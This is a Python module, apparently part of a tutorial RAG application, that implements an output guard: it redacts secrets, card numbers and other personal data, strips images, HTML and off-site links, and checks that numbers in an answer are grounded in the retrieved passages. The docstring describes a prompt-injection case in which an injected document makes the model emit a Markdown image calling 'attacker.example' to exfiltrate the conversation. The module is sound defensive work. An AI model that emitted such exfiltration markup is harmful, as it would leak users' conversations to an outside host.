"""
Section 14: the OUTPUT guard. Every answer passes it before it leaves the server.

    answer ─► redact ─► remove risky Markdown ─► grounding check ─► the client
              secrets,   images, links to        numbers in the
              cards...   other sites, HTML       passages? a verified citation?

Why check what our own model wrote? Because its input can't be fully trusted (a question,
a retrieved document), so its output can't either:

    Sensitive data (OWASP LLM02)   a document holds an API key or a card number; a
                                   question asks for it. Redact what never belongs in a
                                   chat answer, whatever the reason it got there.
    Improper output (OWASP LLM05)  an injected document makes the model write
                                   ![](https://attacker.example/?q=<the conversation>).
                                   The browser loads that image, sending the data, without
                                   a click. So: no images, no links to unknown sites, no HTML.
    Misinformation (OWASP LLM09)   a number that's in no passage was made up (or computed).
                                   Section 5 checks the quotes; this checks the answer itself.

Everything here is plain Python: free, instant, and the same every run.
"""

import re
from dataclasses import dataclass, field
from urllib.parse import urlparse

from langchain_core.documents import Document

# ---------------------------------------------------------------
# Redaction
# ---------------------------------------------------------------
SECRET = (r"\bsk-[A-Za-z0-9_-]{16,}"                  # OpenAI-style keys
          r"|\bdm_[A-Za-z0-9_-]{16,}"                  # DocuMind's own API keys (Section 11)
          r"|\bAKIA[0-9A-Z]{16}\b"                     # AWS access keys
          r"|\bgh[pousr]_[A-Za-z0-9]{30,}"             # GitHub tokens
          r"|\beyJ[\w-]{8,}\.eyJ[\w-]{8,}\.[\w-]{8,}"  # JWTs (Section 11's tokens)
          r"|-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]*?(-----END [A-Z ]*PRIVATE KEY-----|$)"
          r"|(?i:\b(password|passwd|pwd)\s*[:=]\s*\S+)")
PATTERNS = {
    "secret": re.compile(SECRET),
    "card": re.compile(r"(?<![\d-])(?:\d[ -]?){12,18}\d(?![\d-])"),
    "ssn": re.compile(r"\b\d{3}-\d{2}-\d{4}\b"),
    "iban": re.compile(r"\b[A-Z]{2}\d{2}(?: ?[A-Z0-9]{4}){3,7}(?: ?[A-Z0-9]{1,3})?\b"),
    "email": re.compile(r"\b[\w.+-]+@[\w-]+(?:\.[\w-]+)+\b"),
    "phone": re.compile(r"(?<!\w)\+?\d[\d ()-]{7,}\d\b"),
}


def luhn(digits: str) -> bool:
    """The check digit every payment card has: tells a card from any long number."""
    total = 0
    for i, ch in enumerate(reversed(digits)):
        n = int(ch) * (2 if i % 2 else 1)
        total += n - 9 if n > 9 else n
    return total % 10 == 0


def redact(text: str, kinds: list[str]) -> tuple[str, list[str]]:
    """Replace each match with [redacted <kind>]. Returns the text and the kinds found."""
    found = []
    for kind in ("secret", "card", "ssn", "iban", "email", "phone"):  # secrets first
        if kind not in kinds:
            continue

        def replace(match: re.Match, kind=kind) -> str:
            if kind == "card" and not luhn(re.sub(r"\D", "", match.group(0))):
                return match.group(0)  # a long number, not a card
            found.append(kind)
            return f"[redacted {kind}]"

        text = PATTERNS[kind].sub(replace, text)
    return text, found


# ---------------------------------------------------------------
# Markdown that can leak data or run code in a client
# ---------------------------------------------------------------
IMAGE = re.compile(r"!\[[^\]]*\]\([^)]*\)")
LINK = re.compile(r"(?<!!)\[([^\]]+)\]\(\s*<?(https?://[^)\s>]+)>?[^)]*\)")
HTML = re.compile(r"<\s*/?\s*(script|img|iframe|object|embed|style|link|meta|form|svg)\b[^>]*>",
                  re.IGNORECASE)


def host(url: str) -> str:
    return (urlparse(url).hostname or "").lower()


def allowed(url: str, domains: set[str]) -> bool:
    name = host(url)
    return any(name == d or name.endswith("." + d) for d in domains)


def strip_unsafe(text: str, domains: set[str]) -> tuple[str, list[str]]:
    """Remove images and HTML tags; unlink links to sites not in `domains`."""
    removed = []
    if IMAGE.search(text):
        removed += ["image"] * len(IMAGE.findall(text))
        text = IMAGE.sub("", text)
    if HTML.search(text):
        removed += ["html"] * len(HTML.findall(text))
        text = HTML.sub("", text)

    def unlink(match: re.Match) -> str:
        label, url = match.group(1), match.group(2)
        if allowed(url, domains):
            return match.group(0)
        removed.append("link")
        return f"{label} (link removed: {host(url) or 'unknown site'})"

    return LINK.sub(unlink, text), removed


# ---------------------------------------------------------------
# Grounding: is the answer backed by the passages?
# ---------------------------------------------------------------
NUMBER = re.compile(r"(?<![\w.])\d[\d,]*(?:\.\d+)?(?![\w])")


def numbers(text: str) -> set[str]:
    text = re.sub(r"\[\d+\]", " ", text)  # [1] is a citation, not a claim
    return {n.replace(",", "").rstrip(".") for n in NUMBER.findall(text)}


def grounding_problems(answer: str, question: str, documents: list[Document],
                       citations: list[dict], answerable: bool) -> list[str]:
    """What isn't backed by the passages. [] = grounded (or nothing to check)."""
    if not documents or not answerable:
        return []  # chat answers and "I don't know" claim nothing from passages
    problems = []
    seen = numbers(question) | set().union(*(numbers(d.page_content) for d in documents))
    unbacked = sorted(numbers(answer) - seen, key=lambda n: (len(n), n))
    if unbacked:
        problems.append(f"not in the passages: {', '.join(unbacked)}")
    if not any(c.get("verified") is True for c in citations):
        problems.append("no citation could be verified")
    return problems


# ---------------------------------------------------------------
# The guard
# ---------------------------------------------------------------
@dataclass
class OutputGuard:
    redact: list[str] = field(default_factory=lambda: ["card", "ssn", "iban", "secret"])
    allowed_domains: list[str] = field(default_factory=list)
    grounding: str = "warn"  # off | warn | block

    @classmethod
    def from_settings(cls, settings) -> "OutputGuard":
        return cls(list(settings.redact), list(settings.allowed_link_domains),
                   settings.grounding_check)

    def clean(self, text: str, documents: list[Document] | None = None) -> tuple[str, list[str]]:
        """Redact + strip. Also used on the streamed preview, token by token."""
        domains = set(self.allowed_domains) | {
            host(d.metadata["source"]) for d in documents or []
            if d.metadata.get("origin") == "web"}  # the pages a web answer came from
        text, found = redact(text, self.redact)
        text, removed = strip_unsafe(text, domains)
        return text, found + removed

    def preview(self, text: str) -> str:
        return self.clean(text)[0]

    def check(self, state: dict) -> dict:
        """The guard's update to the graph state (see make_output_guard_node)."""
        documents = state.get("documents") or []
        answer, changes = self.clean(state.get("answer", ""), documents)
        warnings = [f"taken out of the answer: {count_words(changes)}"] if changes else []
        update = {"answer": answer}
        # The quotes are shown under the answer: a card number redacted in the answer
        # must not be readable in its quote.
        citations, in_quotes = [], []
        for citation in state.get("citations") or []:
            quote, found = redact(citation.get("quote") or "", self.redact)
            citations.append({**citation, "quote": quote} if found else citation)
            in_quotes += found
        if in_quotes:
            update["citations"] = citations
            warnings.append(f"taken out of the quotes: {count_words(in_quotes)}")
        if self.grounding != "off":
            problems = grounding_problems(answer, state.get("question", ""), documents,
                                          state.get("citations") or [],
                                          state.get("answerable", True))
            if problems and self.grounding == "block":
                from app.generation.generator import NO_ANSWER  # (imports this package)

                update.update(answer=NO_ANSWER, answerable=False, citations=[])
                warnings.append("answer withheld: " + "; ".join(problems))
            elif problems:
                warnings.append("check this answer: " + "; ".join(problems))
        update["warnings"] = warnings
        if warnings:
            update["actions"] = [f"guard → {w}" for w in warnings]
        return update


def count_words(items: list[str]) -> str:
    """["secret", "image", "image"] → "1 secret, 2 images"."""
    counts = {item: items.count(item) for item in dict.fromkeys(items)}
    return ", ".join(f"{n} {item}{'s' if n > 1 else ''}" for item, n in counts.items())
